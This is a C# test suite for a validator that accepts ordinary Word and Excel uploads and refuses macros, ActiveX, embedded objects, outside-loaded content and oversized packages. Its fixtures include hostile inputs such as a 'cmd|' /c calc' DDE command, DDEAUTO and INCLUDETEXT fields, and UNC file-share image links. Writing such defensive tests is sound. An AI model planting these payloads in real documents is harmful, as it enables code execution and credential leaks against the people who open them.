using System.Diagnostics;
using System.IO.Compression;
using System.Text;
using Modules.Records.Application.Attachments;
using Modules.Records.Domain.Common;

namespace Modules.Records.Application.Tests.Attachments;

/// <summary>
/// What a Word document or an Excel workbook may hold (roadmap 1.8, D9, PR 2b): the ordinary ones an office writes are
/// taken; macros, controls, embedded files and whatever is taken from outside the file are refused, however the file names
/// them; and one that can be read two ways, or would take unbounded memory to read, is refused as unreadable.
/// </summary>
public sealed class OfficeDocumentCheckTests
{
    private const string ChartType = "application/vnd.openxmlformats-officedocument.drawingml.chart+xml";
    private const string HeaderType = "application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml";
    private static readonly byte[] Png = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. new byte[64]];
    private static readonly byte[] Ole = [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1, .. new byte[504]];

    // What is taken

    [Fact]
    public async Task A_word_document_is_taken()
    {
        var check = await CheckAsync(OfficeSamples.Word());

        Assert.True(check.IsAccepted, check.Refusal.ToString());
        Assert.Equal((RecordFileKinds.OfficeDocument, OfficeSamples.WordType), (check.Kind, check.ContentType));
        Assert.Equal("docx", RecordFileKinds.DownloadExtension(check.ContentType!));
    }

    [Fact]
    public async Task An_excel_workbook_is_taken()
    {
        var check = await CheckAsync(OfficeSamples.Excel());

        Assert.True(check.IsAccepted, check.Refusal.ToString());
        Assert.Equal((RecordFileKinds.OfficeDocument, OfficeSamples.ExcelType), (check.Kind, check.ContentType));
        Assert.Equal("xlsx", RecordFileKinds.DownloadExtension(check.ContentType!));
    }

    [Fact]
    public async Task What_an_ordinary_document_holds_is_taken()
    {
        // A picture, a header with a page number, a contents list with links to its headings, a link to a web page and one to
        // an e-mail address, a form field, the template it was made from, a printer's settings.
        var document = OfficeSamples.Word(
                OfficeSamples.Field(" TOC \\o \"1-3\" \\h \\z \\u ") + OfficeSamples.Field(" HYPERLINK \\l \"_Toc1\" \\o \"Go to it\" ")
                + OfficeSamples.Field(" HYPERLINK \"https://example.com/a?b=c\" \\t \"_blank\" ") + OfficeSamples.Field(" MERGEFIELD Name ")
                + OfficeSamples.Field(" =2+2 ") + OfficeSamples.Field(" MACROBUTTON NoMacro [Click here and type] ")
                + "<w:p><w:fldSimple w:instr=\" DATE \\@ &quot;d MMMM yyyy&quot; \"><w:r><w:t>1 May 2026</w:t></w:r></w:fldSimple></w:p>"
                + "<w:p><w:r><w:t>He said the words INCLUDEPICTURE and DDEAUTO | to me.</w:t></w:r></w:p>")
            .Default("png", "image/png")
            .Data("word/media/image1.png", Png)
            .Relationship("image", "media/image1.png")
            .Relationship("hyperlink", "https://example.com/", isExternal: true)
            .Relationship("hyperlink", "mailto:records@example.com", isExternal: true)
            .Relationship("hyperlink", "tel:+15555550100", isExternal: true)
            .Part("word/header1.xml", $"<w:hdr {OfficeSamples.WordNamespaces}>{OfficeSamples.Field(" PAGE ")}</w:hdr>", HeaderType)
            .Relationship("header", "header1.xml")
            .Part("word/settings.xml", $"<w:settings {OfficeSamples.WordNamespaces}/>",
                "application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml")
            .Relationship("settings", "settings.xml")
            .Relationship("attachedTemplate", @"file:///C:\Users\jdoe\Templates\Report.dotx", isExternal: true, from: "word/settings.xml")
            .Data("word/printerSettings1.bin", [1, 2, 3, 4], "application/vnd.openxmlformats-officedocument.wordprocessingml.printerSettings");

        var check = await CheckAsync(document);

        Assert.True(check.IsAccepted, check.Refusal.ToString());
    }

    [Theory]
    [InlineData("VLOOKUP(A1,Table1[[#This Row],[In | out]],2,FALSE)")]
    [InlineData("'Property room'!A1&\" | \"&\"c:\\temp\"")]
    [InlineData("HYPERLINK(\"https://example.com\",\"Site\")")]
    [InlineData("'O''Brien'!B2")]
    [InlineData("IMAGES(1)+MYCALL(2)")]
    [InlineData("_xlfn._xlws.FILTER(A1:A9,B1:B9>1)+_xlfn.BYROW(A1:B2,_xleta.SUM)")]
    [InlineData("Files!A1+IMAGE1+INDIRECT(\"Sheet2!A1\")")]
    [InlineData("SUM(Gr\u00F6\u00DFe[Preis])*Tabell\u00E9[St\u00FCck]")]
    [InlineData("[0]!Total+SUM(Table1[In])")]
    [InlineData("MY_CALL(1)+aEXEC(1)+EXECUTED(1)+_xleta.IMAGES")]
    public async Task An_ordinary_formula_is_taken(string formula) =>
        Assert.True((await CheckAsync(OfficeSamples.Excel(Cell(formula)))).IsAccepted);

    [Fact]
    public async Task A_sheet_with_a_check_box_or_a_button_is_taken()
    {
        // As Excel writes one: the sheet names it by the relationship to its settings, and an older drawing shows it.
        Assert.True((await CheckAsync(WithControl("ctrlProp", "ctrlProps/ctrlProp1.xml",
            "<formControlPr xmlns=\"http://schemas.microsoft.com/office/spreadsheetml/2009/9/main\" objectType=\"CheckBox\" fmlaLink=\"$B$2\" lockText=\"1\"/>"))).IsAccepted);
    }

    /// <summary>A workbook whose sheet lists a control reached by a relationship of <paramref name="type"/> to a part holding <paramref name="settings"/>.</summary>
    private static OfficeSamples WithControl(string type, string part, string settings) => OfficeSamples.Excel()
        .Part("xl/worksheets/sheet2.xml",
            $"<worksheet xmlns=\"{OfficeSamples.ExcelNamespace}\" xmlns:r=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships\""
            + " xmlns:mc=\"http://schemas.openxmlformats.org/markup-compatibility/2006\"><sheetData/><controls><mc:AlternateContent><mc:Choice Requires=\"x14\">"
            + "<control shapeId=\"1025\" r:id=\"rId9\" name=\"Check Box 1\"><controlPr defaultSize=\"0\" macro=\"[0]!Tick\"/></control></mc:Choice></mc:AlternateContent></controls></worksheet>",
            "application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml")
        .Relationship("worksheet", "worksheets/sheet2.xml")
        .Relationship(type, "../" + part, from: "xl/worksheets/sheet2.xml", identifier: "rId9")
        .Part("xl/" + part, settings, "application/vnd.ms-excel.controlproperties+xml");

    [Theory]
    [InlineData("ctrlProp", "<ax:ocx ax:classid=\"{D7053240-CE69-11CD-A777-00DD01143C57}\" ax:persistence=\"persistPropertyBag\" xmlns:ax=\"http://schemas.microsoft.com/office/2006/activeX\"/>")]
    [InlineData("image", "<a/>")]
    [InlineData("control", "<a/>")]
    public async Task An_activex_control_in_a_sheet_is_active(string relationship, string settings) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, WithControl(relationship, "ctrlProps/ctrlProp1.xml", settings));

    [Fact]
    public async Task An_equation_in_a_sheets_text_box_is_taken() =>
        Assert.True((await CheckAsync(OfficeSamples.Excel().Part("xl/drawings/drawing1.xml",
            "<a><m:oMath xmlns:m=\"http://schemas.openxmlformats.org/officeDocument/2006/math\"><m:f><m:num><m:r><m:t>1</m:t></m:r></m:num><m:den/></m:f></m:oMath></a>"))).IsAccepted);

    [Fact]
    public async Task A_file_streamed_as_it_was_written_is_taken()
    {
        // LibreOffice and many libraries write an entry's sizes after its data.
        foreach (var (signed, isLong) in new[] { (true, false), (false, false), (true, true), (false, true) })
        {
            var bytes = OfficeSamples.Word().Package(e => e with { Flags = 0x0008, HasDescriptorSignature = signed, HasLongDescriptor = isLong }).Build();

            Assert.True((await CheckAsync(bytes)).IsAccepted, $"signed {signed}, long {isLong}");
        }
    }

    // What the file is

    [Theory]
    [InlineData(OfficeSamples.WordType + ".main+xml", RecordFileRefusal.None)]
    [InlineData("application/vnd.ms-word.document.macroEnabled.main+xml", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("application/vnd.ms-word.template.macroEnabledTemplate.main+xml", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml", RecordFileRefusal.NotARecordFile)]
    [InlineData("application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml", RecordFileRefusal.NotARecordFile)]
    [InlineData("application/vnd.ms-powerpoint.presentation.macroEnabled.main+xml", RecordFileRefusal.NotARecordFile)]
    [InlineData("application/xml", RecordFileRefusal.NotARecordFile)]
    public async Task The_main_parts_type_says_what_the_file_is(string mainType, RecordFileRefusal refusal) =>
        Assert.Equal(refusal, (await CheckAsync(OfficeSamples.Word(mainType: mainType))).Refusal);

    [Fact]
    public async Task A_macro_workbook_is_active() =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel(mainType: "application/vnd.ms-excel.sheet.macroEnabled.main+xml"));

    [Theory]
    // An older Office file, and a newer one with a password, which is wrapped in one.
    [InlineData(512)]
    [InlineData(8)]
    public async Task An_older_or_protected_office_file_is_told_what_to_do(int length)
    {
        var check = await CheckAsync(Ole[..length]);

        Assert.Equal((RecordFileRefusal.OfficeOldFormat, RecordFileKinds.OfficeDocument), (check.Refusal, check.Kind));
    }

    [Fact]
    public async Task An_archive_is_no_record_file()
    {
        var archive = await CheckAsync(new ZipSamples().Entry("photo.txt", "Statement").Build());
        // Named like an office file, but without what every one has.
        var named = await CheckAsync(new ZipSamples().Entry("word/document.xml", "<a/>").Build());

        Assert.Equal((RecordFileRefusal.NotARecordFile, (string?)null), (archive.Refusal, archive.Kind));
        Assert.Equal((RecordFileRefusal.NotARecordFile, (string?)null), (named.Refusal, named.Kind));
    }

    // Macros, controls, embedded files

    [Theory]
    [InlineData("word/vbaProject.bin", "application/vnd.ms-office.vbaProject")]
    [InlineData("word/VBAPROJECT.BIN", "image/png")]
    [InlineData("word/other.bin", "application/vnd.ms-office.vbaProject")]
    [InlineData("word/embeddings/oleObject1.bin", "application/vnd.openxmlformats-officedocument.oleObject")]
    [InlineData("word/embeddings/image1.png", "image/png")]
    [InlineData("word/embeddings/Microsoft_Excel_Sheet1.xlsx", OfficeSamples.ExcelType)]
    [InlineData("word/activeX/activeX1.bin", "application/vnd.ms-office.activeX")]
    [InlineData("word/a.bin", "application/octet-stream")]
    [InlineData("word/afchunk.mht", "message/rfc822")]
    [InlineData("word/afchunk.html", "text/html")]
    [InlineData("word/afchunk.rtf", "application/rtf")]
    [InlineData("word/a.js", "application/javascript")]
    public async Task A_part_that_is_neither_xml_nor_a_picture_font_or_setting_is_active(string name, string type) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Data(name, [1, 2, 3, 4, 5, 6, 7, 8], type));

    [Theory]
    [InlineData("image/png")]
    [InlineData("application/vnd.openxmlformats-officedocument.obfuscatedFont")]
    [InlineData("application/vnd.openxmlformats-officedocument.wordprocessingml.printerSettings")]
    public async Task An_embedded_file_called_something_else_is_active(string type)
    {
        foreach (var data in new[] { Ole, "PK\x03\x04 and the rest"u8.ToArray(), "%PDF-1.7 and the rest"u8.ToArray(), "{\\rtf1 and the rest}"u8.ToArray() })
            await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Data("word/media/image1.bin", data, type));
    }

    [Fact]
    public async Task Xml_that_says_it_is_a_picture_or_a_font_is_unreadable()
    {
        // Some programs find a header by its relationship alone, and would read the field in it.
        var header = $"<w:hdr {OfficeSamples.WordNamespaces}>{OfficeSamples.Field(" INCLUDETEXT \"https://example.com/a\" ")}</w:hdr>";
        foreach (var type in new[] { "image/png", "application/x-fontdata", "application/vnd.openxmlformats-officedocument.obfuscatedFont" })
            foreach (var data in new byte[][]
                     {
                         Encoding.UTF8.GetBytes(header),
                         [0xEF, 0xBB, 0xBF, .. Encoding.UTF8.GetBytes(header)],
                         Encoding.UTF8.GetBytes("<!--\u007F\u00E9-->\r\n" + header),
                         Encoding.UTF8.GetBytes(new string('\n', 100_000) + header),
                         [0xFF, 0xFE, .. Encoding.Unicode.GetBytes(header)],
                         Encoding.BigEndianUnicode.GetBytes(header),
                     })
                await RefusedAsync(RecordFileRefusal.OfficeUnreadable,
                    OfficeSamples.Word().Data("word/header1.xml", data, type).Relationship("header", "header1.xml"));
        // A font's first bytes are scrambled, and may be a "<" among others that no XML holds.
        byte[] font = [(byte)'<', 0x01, 0xB2, 0x00, .. new byte[100]];
        Assert.True((await CheckAsync(OfficeSamples.Word().Data("word/fonts/font1.odttf", font,
            "application/vnd.openxmlformats-officedocument.obfuscatedFont").Relationship("font", "fonts/font1.odttf"))).IsAccepted);
    }

    [Theory]
    [InlineData("<w:p><w:altChunk r:id=\"rId2\" xmlns:r=\"r\"/></w:p>")]
    [InlineData("<w:p><w:r><w:object><w:control r:id=\"rId2\" xmlns:r=\"r\"/></w:object></w:r></w:p>")]
    [InlineData("<w:p><w:r><w:object><o:OLEObject xmlns:o=\"urn:schemas-microsoft-com:office:office\" Type=\"Link\" ProgID=\"Package\"/></w:object></w:r></w:p>")]
    public async Task An_embedded_file_reached_by_a_relationship_of_another_type_is_active(string body) =>
        // Its relationship says it is a picture, and so does its content type.
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word(body)
            .Data("word/media/image1.png", "MIME-Version: 1.0"u8.ToArray(), "image/png").Relationship("image", "media/image1.png"));

    [Theory]
    [InlineData("<path d=\"M0 0\"/><use xlink:href=\"#a\"/><image href=\"data:image/png;base64,iVBORw0KGgo=\"/><a href=\"https://example.com/\"/>", RecordFileRefusal.None)]
    [InlineData("<image xlink:href=\"https://example.com/pixel.png\"/>", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("<image href=\"\\\\server\\share\\a.png\"/>", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("<a href=\"file://server/share\"/>", RecordFileRefusal.OfficeOutsideContent)]
    // LibreOffice goes by the attribute's name alone, whatever its namespace.
    [InlineData("<image y:href=\"file://server/share/a.png\" xmlns:y=\"urn:y\"/>", RecordFileRefusal.OfficeOutsideContent)]
    // Another SVG picture, written out in this one: "<svg ".
    [InlineData("<image href=\"data:image/png;base64,PHN2ZyA=\"/>", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("<image href=\"data:image/svg+xml,&lt;svg/&gt;\"/>", RecordFileRefusal.OfficeOutsideContent)]
    // The same, with a picture behind it that only some programs take for the data.
    [InlineData("<image href=\"data:image/svg+xml,&lt;svg/&gt;;base64,iVBORw0KGgo=\"/>", RecordFileRefusal.OfficeOutsideContent)]
    public async Task An_svg_picture_that_draws_from_outside_is_refused(string drawing, RecordFileRefusal refusal)
    {
        // Word calls it the first, LibreOffice the second.
        foreach (var type in new[] { "image/svg+xml", "image/svg" })
        {
            var check = await CheckAsync(OfficeSamples.Word().Relationship("image", "media/image1.svg").Part("word/media/image1.svg",
                $"<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\">{drawing}</svg>", type));

            Assert.Equal(refusal, check.Refusal);
        }
    }

    [Theory]
    [InlineData("<svg xmlns=\"urn:x\"><image href=\"file://server/share/a.png\"/></svg>", "application/xml")]
    [InlineData("<svg xmlns=\"urn:x\"><use href=\"file://server/share/a.svg\"/></svg>", "application/xml")]
    [InlineData("<g xmlns=\"urn:x\"><use href=\"file://server/share/a.svg\"/></g>", "image/svg+xml")]
    [InlineData("<!-- <svg --><image href=\"file://server/share/a.png\"/>", "application/xml")]
    public async Task An_svg_picture_is_known_by_its_names_not_its_type(string picture, string type) =>
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent,
            OfficeSamples.Word().Relationship("image", "media/image1.svg").Part("word/media/image1.svg", picture, type));

    [Fact]
    public async Task A_picture_is_one_by_its_first_bytes()
    {
        static OfficeSamples With(byte[] start) =>
            OfficeSamples.Word().Data("word/media/image1.png", [.. start, .. new byte[60]], "image/png").Relationship("image", "media/image1.png");
        byte[] drawing = [1, 0, 0, 0, .. new byte[36], .. " EMF"u8];

        foreach (var start in new byte[][]
                 {
                     [0xFF, 0xD8, 0xFF], [.. "GIF89a"u8], [.. "BM"u8], [.. "II*\0"u8], [0x49, 0x49, 0xBC, 1], [0xD7, 0xCD, 0xC6, 0x9A], [1, 0, 9, 0], [0, 0, 1, 0], drawing,
                 })
            Assert.True((await CheckAsync(With(start))).IsAccepted, Convert.ToHexString(start));
        Assert.True((await CheckAsync(OfficeSamples.Word().Data("word/media/image1.png", [], "image/png"))).IsAccepted);

        // An older Mac's drawing, whose file starts with 512 empty bytes; anything else after them is none.
        Assert.True((await CheckAsync(With([.. new byte[522], 0, 0x11, 0x02, 0xFF]))).IsAccepted);
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, With(new byte[526]));

        // A PostScript program, plain and behind a preview: LibreOffice opens both.
        foreach (var start in new byte[][] { [.. "%!PS-Adobe-3.0 EPSF-3.0"u8], [0xC5, 0xD0, 0xD3, 0xC6] })
        {
            await RefusedAsync(RecordFileRefusal.OfficeActiveContent, With(start));
            await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Data("word/fonts/a.odttf", start, "application/x-fontdata"));
        }

        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, With([.. "a program"u8]));
    }

    [Fact]
    public async Task A_compressed_picture_is_one_by_what_is_inside()
    {
        static OfficeSamples With(byte[] data, string type = "image/x-emz") =>
            OfficeSamples.Word().Data("word/media/image1.emz", data, type).Relationship("image", "media/image1.emz");
        byte[] drawing = [1, 0, 0, 0, .. new byte[36], .. " EMF"u8, .. Noise(100_000)];

        Assert.True((await CheckAsync(With(Gzip(drawing)))).IsAccepted);
        Assert.True((await CheckAsync(With(Gzip([0xD7, 0xCD, 0xC6, 0x9A]), "image/x-wmz"))).IsAccepted);

        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, With(Gzip("<svg xmlns=\"http://www.w3.org/2000/svg\"/>"u8)));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, With(Gzip("a program"u8)));
        // Compressed nothing.
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, With([0x1F, 0x8B, 8, .. new byte[7], 3, .. new byte[9]]));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, With([0x1F, 0x8B, 8]));
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, With(Gzip("%!PS-Adobe-3.0 EPSF-3.0"u8)));
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, With(Gzip(Gzip(drawing))));
        // What says it is no picture has no reason to be compressed.
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, With(Gzip(drawing), "application/x-fontdata"));

        static byte[] Gzip(ReadOnlySpan<byte> data)
        {
            using var bytes = new MemoryStream();
            using (var gzip = new GZipStream(bytes, CompressionLevel.Optimal))
                gzip.Write(data);
            return bytes.ToArray();
        }
    }

    [Fact]
    public async Task The_package_an_older_drawing_carries_is_read_too()
    {
        static string Drawing(OfficeSamples package) => Shape(Convert.ToBase64String(package.Build(), Base64FormattingOptions.InsertLineBreaks).Replace("\r\n", "&#xA;"));
        static string Shape(string data) => $"<w:p><w:r><w:pict><v:shape xmlns:o=\"urn:schemas-microsoft-com:office:office\" o:gfxdata=\"{data}\"/></w:pict></w:r></w:p>";

        Assert.True((await CheckAsync(OfficeSamples.Word(Drawing(OfficeSamples.Word())))).IsAccepted);
        Assert.True((await CheckAsync(OfficeSamples.Word(Shape(" ")))).IsAccepted);
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent,
            OfficeSamples.Word(Drawing(OfficeSamples.Word().Relationship("image", @"\\server\share\a.png", isExternal: true))));
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word(Drawing(OfficeSamples.Word(OfficeSamples.Field("DDEAUTO c")))));
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word(Drawing(OfficeSamples.Word().Relationship("oleObject", "a.bin"))));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word(Drawing(OfficeSamples.Word(Drawing(OfficeSamples.Word())))));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word(Shape("not Base64")));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word(Shape(Convert.ToBase64String(Png))));
    }

    [Fact]
    public async Task Drawings_packages_together_have_a_limit()
    {
        // 60 of 2 MB each, of 3 KB as they are written.
        var package = OfficeSamples.Word().Part("a.xml", $"<a>{new string(' ', 2 * 1024 * 1024)}</a>").Data("a.png", Noise(24 * 1024), "image/png").Build();
        var shape = $"<v:shape gfxdata=\"{Convert.ToBase64String(package)}\"/>";

        Assert.True((await CheckAsync(OfficeSamples.Word(shape))).IsAccepted);
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word(string.Concat(Enumerable.Repeat(shape, 60))));

        // Six of 9,000 parts each, which hold next to nothing.
        var parts = OfficeSamples.Word();
        for (var i = 0; i < 9_000; i++)
            parts.Part($"{i}.xml", "<a/>");
        shape = $"<v:shape gfxdata=\"{Convert.ToBase64String(parts.Build())}\"/>";
        Assert.True((await CheckAsync(OfficeSamples.Word(shape))).IsAccepted);
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word(string.Concat(Enumerable.Repeat(shape, 6))));

        // Folders take as long to read.
        var folders = OfficeSamples.Word().Package();
        for (var i = 0; i < 9_000; i++)
            folders.Entry($"{i}/", string.Empty);
        shape = $"<v:shape gfxdata=\"{Convert.ToBase64String(folders.Build())}\"/>";
        Assert.True((await CheckAsync(OfficeSamples.Word(shape))).IsAccepted);
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word(string.Concat(Enumerable.Repeat(shape, 6))));
    }

    [Theory]
    [InlineData("http://schemas.microsoft.com/office/2006/relationships/vbaProject")]
    [InlineData("http://schemas.microsoft.com/office/2006/relationships/keyMapCustomizations")]
    [InlineData("http://schemas.microsoft.com/office/2011/relationships/webextensiontaskpanes")]
    [InlineData("http://schemas.microsoft.com/office/2006/relationships/ui/extensibility")]
    [InlineData("oleObject")]
    [InlineData("OLEOBJECT")]
    [InlineData("package")]
    [InlineData("aFChunk")]
    [InlineData("control")]
    // The other edition of the standard has other addresses.
    [InlineData("http://purl.oclc.org/ooxml/officeDocument/relationships/oleObject")]
    public async Task A_relationship_to_active_content_is_refused_by_its_type(string type)
    {
        // What it leads to is harmless by its name and its content type.
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Part("word/a.xml", "<a/>").Relationship(type, "a.xml"));
        // And from any part, not only the main one.
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent,
            OfficeSamples.Word().Part("word/header1.xml", $"<w:hdr {OfficeSamples.WordNamespaces}/>", HeaderType).Relationship(type, "a.xml", from: "word/header1.xml"));
    }

    [Theory]
    [InlineData("xlMacrosheet", "application/vnd.ms-excel.macrosheet+xml")]
    [InlineData("dialogsheet", "application/vnd.openxmlformats-officedocument.spreadsheetml.dialogsheet+xml")]
    public async Task A_workbooks_macro_sheet_is_active(string relationship, string type)
    {
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel().Part("xl/sheets/a.xml", "<a/>", type));
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel().Part("xl/sheets/a.xml", "<a/>").Relationship(relationship, "sheets/a.xml"));
    }

    [Theory]
    [InlineData("<xdr:sp macro=\"[1]!Run\" xmlns:xdr=\"x\"/>")]
    [InlineData("<xdr:sp macro=\"cmd|' /c calc'!A0\" xmlns:xdr=\"x\"/>")]
    [InlineData("<x:FmlaMacro xmlns:x=\"urn:schemas-microsoft-com:office:excel\">[1]!Run</x:FmlaMacro>")]
    public async Task A_drawing_that_runs_another_workbooks_macro_is_active(string drawing) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel().Part("xl/drawings/drawing1.xml", $"<d>{drawing}</d>"));

    [Fact]
    public async Task An_online_videos_player_is_active() =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word(
            "<w:p><wp15:webVideoPr xmlns:wp15=\"http://schemas.microsoft.com/office/word/2012/wordprocessingDrawing\" embeddedHtml=\"&lt;iframe/&gt;\"/></w:p>"));

    [Theory]
    [InlineData("_AssemblyLocation")]
    [InlineData("_AssemblyName")]
    [InlineData(" _assemblylocation")]
    public async Task An_add_in_named_by_the_documents_properties_is_active(string name)
    {
        var properties = $"<Properties xmlns=\"http://schemas.openxmlformats.org/officeDocument/2006/custom-properties\"><property name=\"{name}\"><t>https://example.com/a.vsto</t></property></Properties>";
        const string type = "application/vnd.openxmlformats-officedocument.custom-properties+xml";
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Part("docProps/custom.xml", properties, type));
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel().Part("docProps/custom.xml", properties, type));
        Assert.True((await CheckAsync(OfficeSamples.Word().Part("docProps/custom.xml", properties.Replace(name, "Case number"), type))).IsAccepted);
    }

    [Fact]
    public async Task A_word_document_held_as_text_is_unreadable()
    {
        // Word shows it in a content control bound to it, with the fields in it. The namespace can be escaped twice; an element's
        // name cannot, but it can be split by a comment.
        const string start = "&lt;pkg:package xmlns:pkg=&quot;http://&amp;#x73;chemas.microsoft.com/office/2006/xmlPackage&quot;&gt;&lt;pkg:part&gt;";
        foreach (var held in new[] { "&lt;pkg:xmlData&gt;", "&lt;xmlData&gt;", "&lt;pkg:xml<!-- a -->Data&gt;", "&lt;pkg:binary<![CDATA[Data>]]>" })
            foreach (var before in new[] { 0, 4_090 })
                await RefusedAsync(RecordFileRefusal.OfficeUnreadable,
                    OfficeSamples.Word().Part("customXml/item1.xml", $"<a>{new string('b', before)}{start}{held}</a>"));
        Assert.True((await CheckAsync(OfficeSamples.Word().Part("customXml/item1.xml", "<a>xmlData, binaryData</a>"))).IsAccepted);
    }

    [Theory]
    // A content control can be bound to an attribute as well as to an element.
    [InlineData("<a b=\"{0}\"/>")]
    // Elements whose text another check reads: a field's instruction and a formula.
    [InlineData("<w:instrText xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\">{0}</w:instrText>")]
    [InlineData("<f>{0}</f>")]
    public async Task A_word_document_held_as_text_is_found_wherever_it_is(string part)
    {
        const string held = "&lt;pkg:package&gt;&lt;pkg:part&gt;&lt;pkg:xmlData&gt;";
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Part("customXml/item1.xml", string.Format(part, held)));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Excel().Part("customXml/item1.xml", string.Format(part, held)));
        Assert.True((await CheckAsync(OfficeSamples.Word().Part("customXml/item1.xml", string.Format(part, "PAGE")))).IsAccepted);
    }

    // What comes from outside

    [Theory]
    [InlineData("<a:blip r:link=\"rId9\" xmlns:a=\"a\"/>")]
    [InlineData("<a:blip s:embed=\"rId9\" xmlns:a=\"a\" xmlns:s=\"http://purl.oclc.org/ooxml/officeDocument/relationships\"/>")]
    [InlineData("<w:subDoc r:id=\"rId9\"/>")]
    [InlineData("<w:attachedTemplate r:id=\"rId9\"/>")]
    [InlineData("<v:imagedata r:id=\"rId9\"/>")]
    [InlineData("<v:fill o:relid=\"rId9\" xmlns:o=\"urn:schemas-microsoft-com:office:office\"/>")]
    public async Task What_loads_by_itself_cannot_use_a_links_relationship(string element)
    {
        const string relationships = "xmlns:r=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships\"";
        OfficeSamples With(string body) =>
            OfficeSamples.Word(body).Relationship("hyperlink", "https://example.com/a", isExternal: true, identifier: "rId9");

        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, With($"<w:p {relationships}>{element}</w:p>"));
        Assert.True((await CheckAsync(With($"<w:p {relationships}><w:hyperlink r:id=\"rId9\"/><a:hlinkClick r:id=\"rId9\" xmlns:a=\"a\"/></w:p>"))).IsAccepted);
    }

    [Fact]
    public async Task Two_relationships_with_one_identifier_are_unreadable() =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/media/a.png", Png, "image/png")
            .Relationship("image", "media/a.png", identifier: "rId9").Relationship("hyperlink", "https://example.com/a", isExternal: true, identifier: "rId9"));

    [Theory]
    [InlineData("<customXsn xmlns=\"http://schemas.microsoft.com/office/2006/metadata/customXsn\"><xsnLocation>https://example.com/a.xsn</xsnLocation><openByDefault>True</openByDefault></customXsn>", false)]
    // What a document from a SharePoint library holds.
    [InlineData("<customXsn xmlns=\"http://schemas.microsoft.com/office/2006/metadata/customXsn\"><xsnLocation> </xsnLocation><openByDefault>True</openByDefault></customXsn>", true)]
    [InlineData("<l:schemaLibrary xmlns:l=\"http://schemas.openxmlformats.org/schemaLibrary/2006/main\"><l:schema l:uri=\"a\" l:manifestLocation=\"https://example.com/a.xml\"/></l:schemaLibrary>", false)]
    [InlineData("<l:schemaLibrary xmlns:l=\"http://schemas.openxmlformats.org/schemaLibrary/2006/main\"><l:schema l:uri=\"a\"/></l:schemaLibrary>", true)]
    public async Task An_older_forms_or_schemas_address_is_refused(string xml, bool isAccepted) =>
        Assert.Equal(isAccepted ? RecordFileRefusal.None : RecordFileRefusal.OfficeOutsideContent,
            (await CheckAsync(OfficeSamples.Word().Part("customXml/item1.xml", xml))).Refusal);

    [Theory]
    [InlineData("Macintosh%20HD:Users:jdoe:Library:Application%20Support:Microsoft:Office:User%20Templates:Report.dotx", true)]
    [InlineData("file:///Macintosh%20HD:Applications:Microsoft%20Office%202011:Report.dotx", true)]
    [InlineData("file://localhost/Users/jdoe/Library/Report.dotx", true)]
    [InlineData("file:///Users/jdoe/Library/Group%20Containers/UBF8T346G9.Office/Report.dotx", true)]
    [InlineData("/Applications/Microsoft%20Word.app/Report.dotx", true)]
    // Another computer's, and folders of this one that may be: a Mac finds a server under /net and /Volumes.
    [InlineData("file://server/Users/jdoe/a.dotx", false)]
    [InlineData("file:////Users/jdoe/a.dotx", false)]
    [InlineData("file:///net/server/a.dotx", false)]
